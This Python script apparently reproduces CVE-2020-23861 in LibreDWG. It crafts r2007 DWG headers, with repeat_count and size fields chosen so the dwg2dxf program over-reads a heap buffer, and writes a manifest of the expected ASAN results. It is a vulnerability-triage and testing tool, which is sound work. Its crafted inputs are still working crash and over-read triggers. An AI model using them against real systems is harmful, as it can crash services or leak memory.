#!/usr/bin/env python3
"""Generate DWG case files for libredwg.cve-2020-23861 by crafting the r2007
file header of the dataset PoC, and print the case manifest.

The reported over-read is in read_system_page (src/decode_r2007.c): the
RS-decoded source buffer `pedata` has block_count*239 bytes, and the page
read (memcpy on the size_comp >= size_uncomp branch, decompress_r2007 on the
other) reads from it; when block_count == 0 the buffer is empty and the read
runs past it.  block_count = ((size_comp+7 & ~7) * repeat_count + 238) / 239,
so repeat_count == 0 (the PoC) forces block_count == 0 while size_comp and
size_uncomp stay positive, giving a memcpy over-read of size_uncomp bytes.

read_system_page's parameters come from the r2007 file header
(pages_map_size_comp / _uncomp / _correction), which on the PoC is RS
interleaved and LZ compressed.  This generator forces the header
uncompressed (compr_len <= 0, so read_file_header memcpy's it straight from
the RS-decoded bytes) and writes chosen int64 fields, so the shipped
program dwg2dxf reaches read_system_page with the chosen size_comp,
size_uncomp and repeat_count.  All other header fields that read_file_header
range-checks are set to sane values so decode does not bail out before
read_system_page.  No library API is driven; every case is a DWG file fed to
the shipped program.

Usage: rspage23861_gen_cases.py <poc-file> <out-dir>
Writes <out-dir>/<case>.dwg for every case and <out-dir>/manifest.tsv with
columns: case repeat_count size_comp size_uncomp branch block_count expect
(expect is the analytic class of the read_system_page read: ASAN when the
memcpy branch reads size_uncomp>0 bytes from an empty block_count==0 buffer,
else OK).  `poc` is the unmodified dataset PoC.
"""
import struct
import sys
import os

poc, outdir = sys.argv[1], sys.argv[2]
os.makedirs(outdir, exist_ok=True)
base = bytearray(open(poc, "rb").read())
FSIZE = len(base)

# r2007_file_header int64 field indices used here
H_HEADER_SIZE, H_FILE_SIZE = 0, 1
H_CORRECTION = 3            # pages_map_correction  (= repeat_count)
H_PAGES_MAP_OFFSET = 7
H_HEADER2_OFFSET = 9
H_SIZE_COMP, H_SIZE_UNCOMP = 10, 11
H_PAGES_AMOUNT, H_PAGES_MAXID = 12, 13
H_NUM_SECTIONS = 20


def craft(correction, size_comp, size_uncomp, out):
    data = bytearray(base)
    hdr = bytearray(data[0x80:0x80 + 0x3d8])
    # de-interleave decode_rs(block_count=3, data_size=239): pedata[i*239+j] = hdr[i + 3*j]
    pedata = bytearray(3 * 239)
    for i in range(3):
        for j in range(239):
            pedata[i * 239 + j] = hdr[i + 3 * j]
    struct.pack_into("<i", pedata, 24, 0)   # compr_len = 0 -> header read uncompressed
    struct.pack_into("<i", pedata, 28, 0)   # len2

    def setf(idx, val):
        struct.pack_into("<q", pedata, 32 + 8 * idx, val)

    # fields read_file_header range-checks (must be in [0, dat->size])
    setf(H_HEADER_SIZE, 0x70)
    setf(H_FILE_SIZE, FSIZE)
    setf(H_PAGES_MAP_OFFSET, 0)
    setf(H_HEADER2_OFFSET, 0)
    setf(H_PAGES_AMOUNT, 1)
    setf(H_PAGES_MAXID, 1)
    setf(H_NUM_SECTIONS, 1)
    # the fields under test
    setf(H_CORRECTION, correction)
    setf(H_SIZE_COMP, size_comp)
    setf(H_SIZE_UNCOMP, size_uncomp)
    # re-interleave
    for i in range(3):
        for j in range(239):
            hdr[i + 3 * j] = pedata[i * 239 + j]
    data[0x80:0x80 + 0x3d8] = hdr
    open(out, "wb").write(data)


def block_count(size_comp, repeat_count):
    pesize = ((size_comp + 7) & ~7) * repeat_count
    return (pesize + 238) // 239


# case name -> (repeat_count, size_comp, size_uncomp)
CASES = {
    "mc_rc0":   (0, 127, 96),      # memcpy branch, block_count 0 -> over-read
    "mc_rc1":   (1, 127, 96),      # memcpy branch, block_count 1 -> safe
    "mc_rc2":   (2, 127, 96),      # memcpy branch, block_count 2 -> safe
    "mc_bigsu": (1, 5000, 4000),   # memcpy branch, large size_uncomp on block_count>=1 -> safe
    "dc_rc0":   (0, 40, 96),       # decompress branch, block_count 0 -> read length 0, safe
    "dc_rc1":   (1, 40, 96),       # decompress branch, block_count 1 -> safe
    "sc0_rc1":  (1, 0, 96),        # size_comp 0 -> block_count 0, decompress branch, safe
}

rows = []
for name, (rc, sc, su) in CASES.items():
    craft(rc, sc, su, os.path.join(outdir, name + ".dwg"))
    bc = block_count(sc, rc)
    branch = "memcpy" if sc >= su else "decompress"
    readlen = su if branch == "memcpy" else min(bc * 239, sc)
    expect = "ASAN" if (readlen > bc * 239) else "OK"
    rows.append((name, rc, sc, su, branch, bc, expect))

# the unmodified dataset PoC
import shutil
shutil.copy(poc, os.path.join(outdir, "poc.dwg"))
rows.append(("poc", 0, 127, 96, "memcpy", 0, "ASAN"))

with open(os.path.join(outdir, "manifest.tsv"), "w") as f:
    f.write("case\trepeat_count\tsize_comp\tsize_uncomp\tbranch\tblock_count\texpect\n")
    for r in rows:
        f.write("\t".join(str(x) for x in r) + "\n")
for r in rows:
    print("\t".join(str(x) for x in r))
